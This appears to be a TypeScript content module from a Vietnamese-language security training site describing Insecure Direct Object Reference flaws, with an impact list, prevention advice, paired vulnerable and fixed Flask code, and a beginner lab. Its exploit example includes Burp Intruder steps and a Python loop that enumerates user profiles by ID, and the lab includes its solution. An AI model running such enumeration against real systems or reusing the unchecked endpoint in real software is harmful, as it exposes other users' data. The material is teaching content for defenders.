import { VulnModule } from "../vulnerabilities";

export const idor: VulnModule = {
  id: "idor",
  title: "Insecure Direct Object Reference (IDOR)",
  icon: "Key",
  category: "Access Control",
  severity: "High",
  owaspRef: "A01:2021 - Broken Access Control",
  description:
    "IDOR xảy ra khi ứng dụng sử dụng user-supplied input để truy cập objects trực tiếp mà không kiểm tra authorization.",
  howItWorks: `# URL bình thường
http://target.com/api/user/123/profile  → User 123's profile

# Attacker thay đổi ID
http://target.com/api/user/124/profile  → User 124's profile (unauthorized!)
http://target.com/api/invoice/1001  → Someone else's invoice

Server không kiểm tra xem user hiện tại có quyền truy cập object đó không.`,
  impact: [
    "Xem thông tin người dùng khác",
    "Sửa đổi dữ liệu của người khác",
    "Xóa resources không thuộc sở hữu",
    "Download file riêng tư",
    "Escalation từ user thường lên admin",
  ],
  prevention: [
    "Kiểm tra authorization cho MỌI request",
    "Sử dụng indirect references (UUIDs thay vì sequential IDs)",
    "Session-based access control",
    "Implement proper access control middleware",
  ],
  examples: [
    {
      title: "User Profile API",
      vulnerableCode: `@app.route('/api/user/<int:user_id>/profile')
@login_required
def get_profile(user_id):
    # ❌ No authorization check - any logged in user can access any profile
    user = db.execute("SELECT * FROM users WHERE id = ?", (user_id,)).fetchone()
    return jsonify(user)`,
      secureCode: `@app.route('/api/user/<int:user_id>/profile')
@login_required
def get_profile(user_id):
    # ✅ Check authorization
    if current_user.id != user_id and not current_user.is_admin:
        return jsonify({'error': 'Forbidden'}), 403
    
    user = db.execute("SELECT * FROM users WHERE id = ?", (user_id,)).fetchone()
    return jsonify(user)`,
      explanation:
        "Luôn kiểm tra xem user hiện tại có quyền truy cập resource được yêu cầu hay không.",
      exploitExample: `# Enumerate user profiles
GET /api/user/1/profile
GET /api/user/2/profile
GET /api/user/3/profile
...

# Burp Intruder:
1. Capture request
2. Send to Intruder
3. Set payload position trên user ID
4. Payload: Numbers 1-1000
5. Filter responses có data

# Script tự động
for i in range(1, 1000):
    r = requests.get(f'http://target.com/api/user/{i}/profile', cookies=session_cookie)
    if r.status_code == 200:
        print(f"User {i}: {r.json()}")`,
    },
  ],
  relatedTools: [
    "Burp Suite Intruder",
    "OWASP ZAP",
    "Autorize (Burp Extension)",
  ],
  labs: [
    {
      id: "idor-lab-1",
      title: "IDOR Lab 1: Access Other Users Data",
      difficulty: "Beginner",
      category: "IDOR",
      description:
        "Truy cập profile và data của users khác bằng cách thay đổi ID.",
      objective: "Đọc được admin profile (ID=1) từ tài khoản user thường.",
      hints: [
        "Đăng nhập bằng tài khoản user thường",
        "Quan sát URL khi xem profile của mình",
        "Thay đổi ID trong URL",
      ],
      solution: `1. Đăng nhập: user/password
2. Xem profile: /api/user/5/profile (your ID = 5)
3. Thay đổi: /api/user/1/profile → Admin's data!`,
      tools: ["Browser", "Burp Suite"],
      steps: [
        "Đăng nhập vào ứng dụng",
        "Truy cập profile của mình, note URL pattern",
        "Thay đổi user ID thành 1",
        "Quan sát response - admin data exposed",
        "Thử enumerate thêm IDs",
      ],
    },
  ],
  references: [
    {
      title: "OWASP IDOR",
      url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References",
    },
    {
      title: "PortSwigger Access Control",
      url: "https://portswigger.net/web-security/access-control/idor",
    },
  ],
};
